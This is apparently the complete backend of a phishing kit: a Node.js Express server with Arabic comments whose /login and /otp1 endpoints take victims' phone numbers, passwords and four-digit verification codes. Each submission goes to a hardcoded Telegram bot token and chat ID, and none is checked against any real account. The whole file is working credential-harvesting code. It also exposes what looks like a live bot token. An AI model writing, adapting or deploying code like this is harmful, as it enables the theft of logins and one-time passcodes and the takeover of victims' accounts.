const express = require("express");
const bodyParser = require("body-parser");
const fetch = require("node-fetch");
const cors = require("cors");

const app = express();
app.use(bodyParser.json());
app.use(cors()); // للسماح للواجهة الأمامية بالاتصال

const BOT_TOKEN = "7928102210:AAFhOzex2bYoCTHv3OD5HYvHK6Dou0ho7Wo";
const CHAT_ID = "7572448236";

// استقبال تسجيل الدخول
app.post("/login", async (req, res) => {
  const { phone, password } = req.body;

  // التحقق من البيانات
  const phoneRegex = /^07[0-9]{8}$/;
  const arabicRegex = /[\u0600-\u06FF]/;

  if (!phoneRegex.test(phone)) {
    return res.json({ success: false, message: "الرقم غير صحيح" });
  }
  if (!password || arabicRegex.test(password)) {
    return res.json({ success: false, message: "كلمة المرور غير صحيحه" });
  }

  // إرسال الرسالة إلى تيليجرام
  const message = `تسجيل دخول:\nرقم الهاتف: ${phone}\nكلمة المرور: ${password}`;

  try {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: CHAT_ID, text: message, parse_mode: "HTML" }),
    });

    res.json({ success: true });
  } catch (error) {
    console.error(error);
    res.json({ success: false, message: "حدث خطأ أثناء الإرسال" });
  }
});

// استقبال رمز التحقق
app.post("/otp1", async (req, res) => {
  const { phone, code } = req.body;

  if (!phone || !/^\d{4}$/.test(code)) {
    return res.json({ success: false, message: "رمز التحقق غير صحيح" });
  }

  const message = `رمز تحقق 1:\nمن: ${phone}\nرمز التحقق: ${code}`;

  try {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: CHAT_ID, text: message, parse_mode: "HTML" }),
    });

    res.json({ success: true });
  } catch (error) {
    console.error(error);
    res.json({ success: false, message: "حدث خطأ أثناء الإرسال" });
  }
});

app.listen(3000, () => console.log("Server running on port 3000"));
